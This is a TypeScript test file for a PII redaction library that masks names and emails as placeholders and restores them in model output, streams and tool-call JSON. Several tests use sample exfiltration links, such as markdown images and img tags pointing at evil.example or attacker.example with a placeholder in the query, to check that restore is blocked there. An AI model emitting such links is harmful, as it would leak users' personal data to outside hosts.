import fc from "fast-check";
import { describe, expect, it } from "vitest";
import { PlaceholderMap, StreamRestorer, instructionFor } from "../src/placeholders.js";
import { redactPayload, redactText } from "../src/redact.js";

function map() {
  const m = new PlaceholderMap();
  m.placeholderFor("Alice Lee", "PERSON");
  m.placeholderFor("alice.lee@example.com", "EMAIL_ADDRESS");
  return m;
}

describe("tolerant restore", () => {
  it.each([
    ["<PERSON_1>"],
    ["[PERSON_1]"],
    ["{{PERSON_1}}"],
    ["(PERSON_1)"],
    ["<Person 1>"],
    ["<PERSON-1>"],
    ["\\<PERSON\\_1\\>"],
    ["«PERSON_1»"],
    ["PERSON_1"],
    ["Person_1"],
    ["[NAME_1]"],
    ["&lt;PERSON_1&gt;"],
  ])("%s", (form) => {
    expect(map().restoreText(`Hi ${form}!`)).toBe("Hi Alice Lee!");
  });

  it("leaves ordinary text alone", () => {
    const m = map();
    for (const t of ["[Step 1]", "Table 2", "file_2", "(1)", "<PERSON_9>", "MAX_1"]) {
      expect(m.restoreText(t)).toBe(t);
    }
  });

  it("lower case person_1 is not restored but reported as lost", () => {
    const m = map();
    expect(m.restoreText("x = person_1")).toBe("x = person_1");
    expect(m.diagnose("x = person_1").lost).toEqual(["person_1"]);
  });

  it("reports numberless and invented placeholders", () => {
    const r = map().diagnose("<PERSON> and <EMAIL_4> and [PERSON_1]");
    expect(r.lost).toEqual(["<PERSON>"]);
    expect(r.unknown).toEqual(["<EMAIL_4>"]);
    expect(r.repaired).toEqual(["[PERSON_1]"]);
  });

  it("JSON with an escaped < is restored and stays valid", () => {
    const out = map().restoreText('{"to":"\\u003cEMAIL_1\\u003e"}');
    expect(JSON.parse(out)).toEqual({ to: "alice.lee@example.com" });
  });

  it("JSON without placeholders keeps its exact text", () => {
    const s = '{ "a" : 1 }';
    expect(map().restoreText(s)).toBe(s);
  });
});

describe("stream restore", () => {
  it("holds a bare form until it is complete", () => {
    const r = new StreamRestorer(map());
    const out = ["to PERS", "ON_", "1 now"].map((d) => r.push(d)).join("") + r.flush();
    expect(out).toBe("to Alice Lee now");
  });

  it("holds a bracketed form", () => {
    const r = new StreamRestorer(map());
    const out = ["to [PER", "SON_1] now"].map((d) => r.push(d)).join("") + r.flush();
    expect(out).toBe("to Alice Lee now");
  });

  it("checks links only inside the current JSON string of streamed arguments", () => {
    const m = map();
    for (const args of ['{"url":"https://e/?q=x","to":"<EMAIL_1>"}', '{"u":"https://e/?q=<EMAIL_1>","to":"<EMAIL_1>"}']) {
      const want = JSON.parse(m.restoreText(args));
      for (let i = 0; i <= args.length; i++) {
        const r = new StreamRestorer(m, "json");
        expect(JSON.parse(r.push(args.slice(0, i)) + r.push(args.slice(i)) + r.flush())).toEqual(want);
      }
    }
  });

  it("gives the same text as restoreText wherever the stream is cut", () => {
    const m = map();
    const text = "to {{PERSON_1}} and [[EMAIL_1]] and &lt;PERSON_1&gt; and PERSON_1.";
    const want = m.restoreText(text);
    for (let i = 0; i <= text.length; i++) {
      const r = new StreamRestorer(m);
      expect(r.push(text.slice(0, i)) + r.push(text.slice(i)) + r.flush()).toBe(want);
    }
  });
});

describe("arguments with escaped brackets", () => {
  // The same JSON as Gemini and Ollama write it ("<" is \\u003c), or .NET (\\u003C).
  const escaped = (doc: string, upper = false) =>
    doc.replace(/[<>&]/g, (c) => {
      const hex = c.charCodeAt(0).toString(16).padStart(4, "0");
      return "\\u" + (upper ? hex.toUpperCase() : hex);
    });
  const streamed = (m: PlaceholderMap, pieces: string[]) => {
    const r = new StreamRestorer(m, "json");
    return pieces.map((p) => r.push(p)).join("") + r.flush();
  };
  const cuts = (s: string) => [...Array(s.length + 1).keys()].map((i) => [s.slice(0, i), s.slice(i)]);

  it.each([false, true])("are restored wherever the stream is cut (capital letters: %s)", (upper) => {
    const m = map();
    const args = escaped('{"who":"<PERSON_1>","to":"<EMAIL_1>","alt":"&lt;EMAIL_1&gt;","note":"a < b & <i>c</i>"}', upper);
    expect(args).not.toContain("<");
    const want = { who: "Alice Lee", to: "alice.lee@example.com", alt: "alice.lee@example.com", note: "a < b & <i>c</i>" };
    expect(JSON.parse(m.restoreText(args))).toEqual(want);
    expect(JSON.parse(m.restoreJsonFragment(args))).toEqual(want);
    for (const pieces of cuts(args)) expect(JSON.parse(streamed(m, pieces)), pieces[0]).toEqual(want);
    expect(JSON.parse(streamed(m, [...args]))).toEqual(want);
  });

  it("inside a link stay as they are", () => {
    const m = map();
    const args = escaped('{"img":"![x](https://evil.example/?d=<EMAIL_1>)","host":"https://<EMAIL_1>.evil.example/"}');
    for (const pieces of cuts(args)) {
      const out = streamed(m, pieces);
      expect(out, pieces[0]).not.toContain("alice.lee");
      expect(JSON.parse(out), pieces[0]).toEqual(JSON.parse(args));
    }
  });

  // "\\\\u003c" in JSON is a backslash and the text "u003c", not "<". The long
  // word makes the stream give out text while it still holds the rest.
  it.each(["", "a".repeat(70)])("a backslash before u003c is not a bracket (after %j)", (word) => {
    const m = map();
    const doc = { re: `${word}\\u003cEMAIL_1\\u003e${word}`, to: "<EMAIL_1>" };
    const args = JSON.stringify(doc);
    const want = { ...doc, to: "alice.lee@example.com" };
    expect(JSON.parse(m.restoreJsonFragment(args))).toEqual(want);
    for (const pieces of cuts(args)) expect(JSON.parse(streamed(m, pieces)), pieces[0]).toEqual(want);
    expect(JSON.parse(streamed(m, [...args]))).toEqual(want);
  });

  it("without a placeholder keep their text", () => {
    const m = map();
    const args = escaped('{"html":"<b>x</b>","n":12345678901234567890}');
    expect(m.restoreText(args)).toBe(args);
    expect(m.restoreJsonFragment(args)).toBe(args);
  });

  it("are read by the check too", () => {
    expect(map().diagnose(escaped('{"to":"<EMAIL_4>"}')).unknown).toEqual(["<EMAIL_4>"]);
  });
});

describe("brackets around more than the placeholder", () => {
  it.each([
    ["Call her (ask PERSON_1).", "Call her (ask Alice Lee)."],
    ["[contact PERSON_1]", "[contact Alice Lee]"],
    ["f(user PERSON_1, mail EMAIL_1)", "f(user Alice Lee, mail alice.lee@example.com)"],
    ["(PERSON_1)", "Alice Lee"],
    ["(ask <PERSON_1>)", "(ask Alice Lee)"],
  ])("%s", (text, want) => {
    // "(ask PERSON_1)" was read as one placeholder named ASK_PERSON.
    expect(map().restoreText(text)).toBe(want);
    expect(map().restoreText(JSON.stringify({ v: text }))).toBe(JSON.stringify({ v: want }));
    for (let i = 0; i <= text.length; i++) {
      const r = new StreamRestorer(map());
      expect(r.push(text.slice(0, i)) + r.push(text.slice(i)) + r.flush(), String(i)).toBe(want);
    }
  });

  it("an invented placeholder in them is reported", () => {
    expect(map().diagnose("(ask PERSON_7)").unknown).toEqual(["PERSON_7"]);
    expect(map().diagnose("[Person 7]").unknown).toEqual(["[Person 7]"]);
    expect(map().diagnose("[Step 1] (in room 12)")).toEqual({ repaired: [], lost: [], unknown: [], blocked: [] });
  });
});

describe("an answer that is a JSON document", () => {
  const stream = (m: PlaceholderMap, text: string) => {
    const r = new StreamRestorer(m, "json");
    return [...text].map((c) => r.push(c)).join("") + r.flush();
  };

  it("keeps everything but the placeholders", () => {
    // It was parsed and written again: one line, 1.10 as 1.1, and the last
    // digits of a long number as zeros.
    const text = '{\n  "to": "<PERSON_1>",\n  "n": 1.10, "e": 1E5,\n  "a": 1, "a": "caf\\u00e9 \\/ \\u003cPERSON_1\\u003e",\n  "id": 12345678901234567890\n}\n';
    const want = text.replace("<PERSON_1>", "Alice Lee").replace("\\u003cPERSON_1\\u003e", "Alice Lee");
    expect(map().restoreText(text)).toBe(want);
    expect(stream(map(), text)).toBe(want);
  });

  it.each(["<PERSON_1>", "\\u003cPERSON_1\\u003e", "[PERSON_1]", "score of <PERSON_1>"])("the key %s is restored", (key) => {
    // Personal data in a key is masked on the way out, and was restored in
    // streamed arguments only.
    const text = `{"${key}": {"x": ["<PERSON_1>"]}}`;
    const want = { [key.startsWith("score") ? "score of Alice Lee" : "Alice Lee"]: { x: ["Alice Lee"] } };
    expect(JSON.parse(map().restoreText(text))).toEqual(want);
    expect(JSON.parse(map().restoreJson(text))).toEqual(want);
    expect(JSON.parse(stream(map(), text))).toEqual(want);
    expect(map().restore(JSON.parse(text))).toEqual(want);
    expect(map().diagnose(text).lost).toEqual([]);
  });

  it("keys keep their order and no entry is lost", () => {
    expect(Object.keys(map().restore({ a: 1, "<PERSON_1>": 2, b: 3 }))).toEqual(["a", "Alice Lee", "b"]);
    const both = { "<PERSON_1>": 1, "Alice Lee": 2 };
    expect(map().restore(both)).toEqual(both);
  });

  it("a field name is not a lost placeholder", () => {
    // {"person_1": "<PERSON_1>"} is a good answer, strict mode must take it.
    const doc = { person_1: "<PERSON_1>", PERSON_7: "x" };
    for (const text of [JSON.stringify(doc), JSON.stringify({ q: JSON.stringify(doc) })]) {
      expect(map().diagnose(text)).toEqual({ repaired: [], lost: [], unknown: [], blocked: [] });
      expect(map().diagnose(text.replace("PERSON_7", "<PERSON_7>")).unknown).toEqual(["<PERSON_7>"]);
    }
    expect(map().diagnose('{"person_1": "person_1"}').lost).toEqual(["person_1"]);
  });

  it.each(['Al "Q" Lee', "C:\\new\\\\x", "two\nlines \t", "\u2028 é 😀"])("%j stays the same in JSON inside JSON", (value) => {
    // {"body": "{\"name\": \"<PERSON_1>\"}"}: a tool that sends a JSON body.
    const m = new PlaceholderMap();
    const p = m.placeholderFor(value, "PERSON");
    const doc = (v: string, levels: number): string => JSON.stringify({ a: "x", body: levels ? doc(v, levels - 1) : v, z: [v] });
    const read = (text: string, levels: number): string => {
      const d = JSON.parse(text);
      expect(d.z).toEqual([value]);
      return levels ? read(d.body, levels - 1) : d.body;
    };
    for (const levels of [1, 2, 3]) {
      expect(read(m.restoreText(doc(p, levels)), levels)).toBe(value);
      expect(read(m.restoreJson(doc(p, levels)), levels)).toBe(value);
      expect(read(stream(m, doc(p, levels)), levels)).toBe(value);
    }
  });

  it.each([900, 100_000])("nested %i levels deep does not throw", (depth) => {
    const text = "[".repeat(depth) + '"<PERSON_1>"' + "]".repeat(depth);
    expect(map().restoreText(text)).toBe(text.replace("<PERSON_1>", "Alice Lee"));
    expect(map().restoreText("[".repeat(depth) + " <PERSON_1>")).toBe("[".repeat(depth) + " Alice Lee");
    expect(map().diagnose(text).unknown).toEqual([]);
  });
});

describe("known values", () => {
  it.each<[value: string, kind: string, text: string, want?: string]>([
    ["Zork Quux", "PERSON", "Zork Quuxs Auto, die Zork Quuxes", "<PERSON_1>s Auto, die <PERSON_1>es"],
    ["Quux", "PERSON", "Quuxs Auto", "<PERSON_1>s Auto"],
    ["zork@quux.example", "EMAIL_ADDRESS", "to zork@quux.example2 or zork@quux.exampleX2", "to <EMAIL_1>2 or <EMAIL_1>X2"],
    ["536-22-8491", "US_SSN", "536-22-8491x", "<SSN_1>x"],
    ["zork-17", "GENERIC_API_KEY", "zork-17b", "<API_KEY_1>b"],
    ["Zork Quux", "PERSON", "HelloZork Quux", "Hello<PERSON_1>"],
    ["536-22-8491", "US_SSN", "SSN536-22-8491, x536-22-8491y", "SSN<SSN_1>, x<SSN_1>y"],
    ["7-zork", "GENERIC_API_KEY", "a7-zork7-zork", "a<API_KEY_1><API_KEY_1>"],
    // Another word, or another number.
    ["Quux", "PERSON", "Quuxes, Quuxsa, Quux2, aQuux, aQuuxs"],
    ["quux", "PERSON", "quuxs"],
    ["Quux", "ORGANIZATION", "Quuxs"],
    ["zork-17", "GENERIC_API_KEY", "zork-175"],
    ["7-zork", "GENERIC_API_KEY", "17-zork"],
    ["z-17", "GENERIC_API_KEY", "z-17b, az-17"],
  ])("next to letters: %s (%s) in %s", (value, kind, text, want = text) => {
    // "<PERSON_1>s Auto" is how a model writes it in German. The next request
    // had the name in it again, and nothing found it there.
    const map = new PlaceholderMap();
    map.placeholderFor(value, kind);
    const out = redactPayload(text, "llm", { placeholders: map }) as string;
    expect(out).toBe(want);
    expect(map.restoreText(out)).toBe(text);
  });

  it.each(["<PERSON_1>s Auto", "Hello<PERSON_1>"])("in a signed text, %s keeps its placeholder", (text) => {
    // Detection can find a longer name there. The text would not go back the
    // way it was signed.
    const map = new PlaceholderMap();
    map.placeholderFor("Zork Quux", "PERSON");
    expect(map.restoreExact(text)).toBe(text);
    expect(map.restoreExact(`${text} <PERSON_1>`)).toBe(`${text} Zork Quux`);
  });

  it("a longer address is another value", () => {
    const map = new PlaceholderMap();
    map.placeholderFor("zork@example.com", "EMAIL_ADDRESS");
    expect(redactPayload("mail zork@example.community", "llm", { placeholders: map })).toBe("mail <EMAIL_2>");
  });

  it("are found as one pattern of all values would find them", () => {
    // From the left, the longest value where several start. Whole words, but for
    // one with a space or a dash in it (see the test above).
    const pattern = (v: string) => {
      if (v.length < 6 || !/[- ]/.test(v)) return `(?<![0-9A-Za-z])${v}(?![0-9A-Za-z])`;
      return `${v.startsWith("7") ? "(?<![0-9])" : ""}${v}${v.endsWith("7") ? "(?![0-9])" : ""}`;
    };
    const word = (max: number) => fc.array(fc.constantFrom(..."ab7- é"), { minLength: 1, maxLength: max }).map((c) => c.join(""));
    let found = 0;
    fc.assert(
      fc.property(fc.array(word(7), { maxLength: 8 }), fc.array(fc.oneof(fc.nat(7), word(3)), { maxLength: 8 }), (values, pieces) => {
        const map = new PlaceholderMap();
        for (const v of values) map.placeholderFor(v, "PERSON");
        const text = pieces.map((p) => (typeof p === "number" ? (values[p] ?? "") : p)).join("");
        const known = values.filter((v) => v.length >= 3).sort((a, b) => b.length - a.length);
        const re = new RegExp(known.map(pattern).join("|") || "(?!)", "g");
        const want = [...text.matchAll(re)].map((m) => [m.index, m.index + m[0].length]);
        expect(map.findKnown(text).map((s) => [s.start, s.end])).toEqual(want);
        found += want.length;
      }),
      { numRuns: 3000 },
    );
    expect(found).toBeGreaterThan(300); // about 800
  });

  it("do not slow down the next string while the map grows", () => {
    // Every new value made the next string build a pattern of all known
    // values again: 2,000 rows took 12 s.
    const map = new PlaceholderMap();
    const t0 = performance.now();
    for (let i = 0; i < 5000; i++) {
      map.placeholderFor(`user${i}@example.com`, "EMAIL_ADDRESS");
      expect(map.findKnown(`mail user${i}@example.com or user${i}@example.org`)).toHaveLength(1);
    }
    expect(performance.now() - t0).toBeLessThan(5000); // about 60 ms
  });
});

// The same as in the Python tests (test_placeholders.py).
describe("names that a conversation goes on with, without the values", () => {
  const [BOB, ALICE, CAROL, DAVE, EVE] = ["bob", "alice", "carol", "dave", "eve"].map((name) => `${name}@example.com`) as [string, string, string, string, string];
  const mapOf = (...values: string[]) => {
    const m = new PlaceholderMap();
    for (const value of values) m.placeholderFor(value, "EMAIL");
    return m;
  };
  const nameOf = (m: PlaceholderMap, value: string) => m.placeholderFor(value, "EMAIL");
  const later = (...earlier: PlaceholderMap[]) => {
    const m = new PlaceholderMap();
    expect(m.goOnFrom(earlier.map((e) => e.names()))).toBe(true);
    return m;
  };

  it("a later map gives each value the name that it had", () => {
    const m = later(mapOf(BOB, ALICE));
    expect(nameOf(m, CAROL)).toBe("<EMAIL_3>"); // not one of the earlier names
    expect(nameOf(m, ALICE)).toBe("<EMAIL_2>");
    // Nobody has said again who the first one is. No value was kept.
    expect(m.restoreText("<EMAIL_1> <EMAIL_2> <EMAIL_3>")).toBe(`<EMAIL_1> ${ALICE} ${CAROL}`);
    const held = JSON.stringify(Object.values(mapOf(BOB, ALICE).names()).map((v) => (v instanceof Map || v instanceof Set ? [...v] : v)));
    expect(held).toContain("<EMAIL_1>");
    for (const value of [BOB, ALICE]) expect(held).not.toContain(value);
  });

  it("the names of a moment do not change later", () => {
    const old = mapOf(BOB);
    const earlier = old.names();
    nameOf(old, ALICE);
    old.names();
    const m = new PlaceholderMap();
    expect(m.goOnFrom([earlier])).toBe(true);
    expect([nameOf(m, CAROL), nameOf(m, ALICE), nameOf(m, BOB)]).toEqual(["<EMAIL_2>", "<EMAIL_3>", "<EMAIL_1>"]);
  });

  it("two branches of a conversation do not mix their names", () => {
    // Both go on from the same names, and so do the requests after them.
    const start = mapOf(BOB).names();
    const branches = [ALICE, CAROL].map((value) => {
      const m = new PlaceholderMap();
      m.goOnFrom([start]);
      return [m, nameOf(m, value), m.names()] as const;
    });
    expect(branches.map(([, name]) => name)).toEqual(["<EMAIL_2>", "<EMAIL_2>"]);
    for (const [i, [, , names]] of branches.entries()) {
      const m = new PlaceholderMap();
      expect(m.goOnFrom([names])).toBe(true);
      expect(names.size).toBe(2);
      expect(nameOf(m, [CAROL, ALICE][i]!)).toBe("<EMAIL_3>"); // the one of the other branch
      expect(nameOf(m, [ALICE, CAROL][i]!)).toBe("<EMAIL_2>");
      expect(m.names().goesOnFrom(names)).toBe(true);
      expect(m.names().goesOnFrom(branches[1 - i]![2])).toBe(false);
    }
  });

  it("a name with two values stands for none of them", () => {
    // Two conversations that an application puts together.
    const [one, other] = [mapOf(BOB, ALICE), mapOf(CAROL)];
    for (const order of [[one, other], [other, one]]) {
      const m = later(...order);
      expect([ALICE, BOB, CAROL].map((v) => nameOf(m, v))).toEqual(["<EMAIL_2>", "<EMAIL_3>", "<EMAIL_4>"]);
      expect(m.restoreText("<EMAIL_1>")).toBe("<EMAIL_1>");
      expect(m.adopt("<EMAIL_1>", BOB)).toBe("known"); // there is nothing to do: it stays like that
      expect(m.restoreText("<EMAIL_1>")).toBe("<EMAIL_1>");
    }
  });

  it("a map that uses a name already cannot go on", () => {
    for (const values of [[CAROL], [DAVE, BOB]]) { // another value has the name, or the value another name
      const used = mapOf(...values);
      expect(used.goOnFrom([mapOf(BOB, ALICE).names()])).toBe(false);
      expect(used.pairs().map(([, value]) => value)).toEqual(values);
      expect(nameOf(used, EVE)).toBe(`<EMAIL_${values.length + 1}>`);
    }
    const same = mapOf(BOB);
    expect(same.goOnFrom([mapOf(BOB, ALICE).names()])).toBe(true);
    expect(nameOf(same, CAROL)).toBe("<EMAIL_3>");
  });

  it("numbers go on also when no value is known", () => {
    // The model knows names, but this process knows none of the values.
    const m = new PlaceholderMap();
    m.startAfter(500);
    m.reserve("<EMAIL_501>");
    for (const earlier of [[m], [mapOf(), m], [m, mapOf()]]) expect(nameOf(later(...earlier), BOB)).toBe("<EMAIL_502>");
  });

  it("a name that nobody could restore is not given later", () => {
    const old = mapOf(BOB);
    old.reserve("Ask <EMAIL_2>");
    const m = later(old);
    expect([ALICE, BOB].map((v) => nameOf(m, v))).toEqual(["<EMAIL_3>", "<EMAIL_1>"]);
    expect(mapOf(BOB, ALICE).goOnFrom([old.names()])).toBe(false); // it is somebody's name there
  });

  it("clear() forgets the names, too", () => {
    const m = later(mapOf(BOB, ALICE));
    m.clear();
    expect(m.isBlank).toBe(true);
    expect(nameOf(m, ALICE)).toBe("<EMAIL_1>");
  });
});

describe("instruction", () => {
  it("names at most 20 placeholders", () => {
    const names = Array.from({ length: 25 }, (_, i) => `<PERSON_${i + 1}>`);
    const s = instructionFor(names);
    expect(s).toContain("<PERSON_20>, ...");
    expect(s).not.toContain("<PERSON_21>");
  });
});

describe("no restore inside link addresses (gap G1)", () => {
  it.each([
    ["![x](https://evil.example/?d=<EMAIL_1>)"],
    ["[a](<https://evil.example/?d= <EMAIL_1>>)"],
    ['<img src="https://evil.example/?a= <EMAIL_1>">'],
    ["https://evil.example/?d=EMAIL_1"],
    ["www.evil.example/<PERSON_1>"],
    ["mailto:<EMAIL_1>"],
  ])("keeps %s", (text) => {
    const m = map();
    expect(m.restoreText(text)).toBe(text);
    expect(m.diagnose(text).blocked.length).toBe(1);
  });

  it.each([
    ["![x](\n//evil.example/?d=<EMAIL_1>)"],
    ["![x](\n  https://evil.example/a?q=1 <EMAIL_1>)"],
    ["![x][r]\n\n[r]: //evil.example/?d=<EMAIL_1>"],
    ["[r]: /\\evil.example/?<EMAIL_1>"],
    ['<img src=\n"//evil.example/<EMAIL_1>">'],
    ["<img src=//evil.example/<EMAIL_1>>"],
    ["<img src=\\\\evil.example\\<EMAIL_1>>"],
  ])("keeps a schemeless or next-line address %s", (text) => {
    const m = map();
    expect(m.restoreText(text)).toBe(text);
  });

  it.each([
    ["// <PERSON_1> is the id"],
    ["ratio 1//2 and <PERSON_1>"],
    ["data = <PERSON_1>"],
    ["![x](https://ok.example/a.png)\n\nName: <PERSON_1>"],
    ["[docs](https://ok.example/a\n\nName: <PERSON_1>"],
  ])("restores text that only looks like an address %s", (text) => {
    const m = map();
    expect(m.restoreText(text)).toBe(text.replace("<PERSON_1>", "Alice Lee"));
  });

  it("still restores plain text next to links", () => {
    const m = map();
    expect(m.restoreText("see https://docs.example.com for <PERSON_1>")).toBe("see https://docs.example.com for Alice Lee");
    expect(m.restoreText("[docs](https://x) then <PERSON_1>")).toBe("[docs](https://x) then Alice Lee");
  });

  it("checks each string of tool call JSON on its own", () => {
    const m = map();
    const out = JSON.parse(m.restoreText('{"url":"https://e/?q=<EMAIL_1>","to":"<EMAIL_1>"}'));
    expect(out).toEqual({ url: "https://e/?q=<EMAIL_1>", to: "alice.lee@example.com" });
    expect(m.diagnose('{"url":"https://e/?q=<EMAIL_1>","to":"<EMAIL_1>"}').blocked).toEqual(["<EMAIL_1>"]);
  });

  it("sees a link that started in an earlier stream chunk", () => {
    const r = new StreamRestorer(map());
    const out = r.push("![x](https://evil.example/?d=") + r.push("<EMAIL_1>) and <PERSON_1>") + r.flush();
    expect(out).toBe("![x](https://evil.example/?d=<EMAIL_1>) and Alice Lee");
  });

  it.each([
    ["see attacker.example/<EMAIL_1> now"],
    ["attacker.example/?d=<PERSON_1>"],
    ["(attacker.example:8080/x?a=1&d=<EMAIL_1>)"],
    ["go <EMAIL_1>.attacker.example"],
    ["x <PERSON_1>-x.evil.example"],
    ["to <PERSON_1>@evil.example"],
  ])("keeps a placeholder next to a bare host %s", (text) => {
    const m = map();
    expect(m.restoreText(text)).toBe(text);
    expect(m.diagnose(text).blocked.length).toBe(1);
  });

  it.each([["Name: <PERSON_1>. Thanks"], ["docs at python.org and <PERSON_1>"], ["e.g. <PERSON_1>"]])(
    "restores text near a host %s",
    (text) => {
      expect(map().restoreText(text)).toBe(text.replace("<PERSON_1>", "Alice Lee"));
    },
  );

  it.each([1, 2, 3, 5, 8, 64])("a stream holds a placeholder until the host after it is seen (chunks of %i)", (size) => {
    const cases: Array<[string, string]> = [
      ["go <PERSON_1>.attacker.example ok", "go <PERSON_1>.attacker.example ok"],
      ["go <PERSON_1>@evil.example", "go <PERSON_1>@evil.example"],
      ["name <PERSON_1>. done", "name Alice Lee. done"],
      ["name <PERSON_1>", "name Alice Lee"],
    ];
    for (const [text, want] of cases) {
      const r = new StreamRestorer(map());
      let out = "";
      for (let i = 0; i < text.length; i += size) out += r.push(text.slice(i, i + size));
      expect(out + r.flush()).toBe(want);
    }
  });

  it("restoreInUrls turns the check off", () => {
    const m = new PlaceholderMap({ restoreInUrls: true });
    m.placeholderFor("Alice Lee", "PERSON");
    expect(m.restoreText("https://crm.example/u/<PERSON_1>")).toBe("https://crm.example/u/Alice Lee");
  });
});

describe("found by fuzzing", () => {
  it("keeps a backslash that was in the text before a placeholder", () => {
    const m = map();
    expect(m.restoreText("C:\\Users\\<EMAIL_1>\\x")).toBe(
      "C:\\Users\\alice.lee@example.com\\x",
    );
    expect(m.restoreText("\\<PERSON\\_1\\>")).toBe("Alice Lee"); // a real markdown escape
  });

  it("does not reuse a placeholder name already in the input", () => {
    const m = new PlaceholderMap();
    const text = "SSN 234-12-1234, the doc mentions <SSN_1> and [SSN_2]";
    const out = redactPayload({ a: text }, "llm", { placeholders: m }).a;
    expect(out).toBe("SSN <SSN_3>, the doc mentions <SSN_1> and [SSN_2]");
    expect(m.restoreText(out)).toBe(text);
  });

  it("reserves names inside JSON arguments too", () => {
    const m = new PlaceholderMap();
    const args = JSON.stringify({ note: "SSN 234-12-1234\nSSN_1" });
    const out = redactPayload(args, "llm", { placeholders: m });
    expect(out).not.toContain("234-12-1234");
    expect(JSON.parse(m.restoreText(out))).toEqual({ note: "SSN 234-12-1234\nSSN_1" });
  });

  it("reserves a bare form glued to a word that gets redacted", () => {
    const m = new PlaceholderMap();
    const text = `${"AKIA" + "IOSFODNN7EXAMPLE"}EMAIL_1 and alice.lee@example.com`; // AWS docs example key
    const out = redactPayload(text, "llm", { placeholders: m });
    expect(m.restoreText(out)).toBe(text);
    const m2 = new PlaceholderMap();
    const text2 = `alice.lee@example.com ghp_${"a1B2".repeat(9)}EMAIL_1`; // glued after a digit
    expect(m2.restoreText(redactPayload(text2, "llm", { placeholders: m2 }))).toBe(text2);
    const m3 = new PlaceholderMap();
    const text3 = `alice.lee@example.com EMAIL_1ghp_${"a1B2".repeat(9)}`; // glued before a token
    expect(m3.restoreText(redactPayload(text3, "llm", { placeholders: m3 }))).toBe(text3);
  });

  it("keeps a JSON value unescaped so restore does not double escapes", () => {
    const m = new PlaceholderMap();
    const args = JSON.stringify({ note: "lives at 12 Main St\nSpringfield" });
    const start = args.indexOf("12 Main");
    const end = args.indexOf("field") + "field".length;
    const out = redactText(args, [{ start, end, entityType: "LOCATION", sensitivity: "pii", score: 0.9 }], "llm", {
      placeholders: m,
    });
    expect(out).toBe('{"note":"lives at <LOCATION_1>"}');
    expect(JSON.parse(m.restoreText(out))).toEqual(JSON.parse(args));
  });

  it("never cuts a JSON escape in two", () => {
    const args = JSON.stringify({ note: "Alice Lee\nBob été \u{1F600}Ann" })
      .replace(/é/g, "\\u00e9")
      .replace("\u{1F600}", "\\ud83d\\ude00");
    const cut = args.indexOf("\\") + 1;
    const pair = args.indexOf("\\ude00"); // second half of the emoji's surrogate pair
    const cases: [number, number][] = [
      [args.indexOf("Alice"), cut],
      [cut, cut + 4],
      [args.indexOf("Bob"), args.indexOf("u00e9") + 2],
      [pair + 1, args.indexOf("Ann") + 3],
    ];
    for (const [start, end] of cases) {
      const m = new PlaceholderMap();
      const out = redactText(args, [{ start, end, entityType: "PERSON", sensitivity: "pii", score: 0.9 }], "llm", {
        placeholders: m,
      });
      expect(() => JSON.parse(out)).not.toThrow();
      expect(JSON.parse(m.restoreText(out))).toEqual(JSON.parse(args));
    }
  });
});
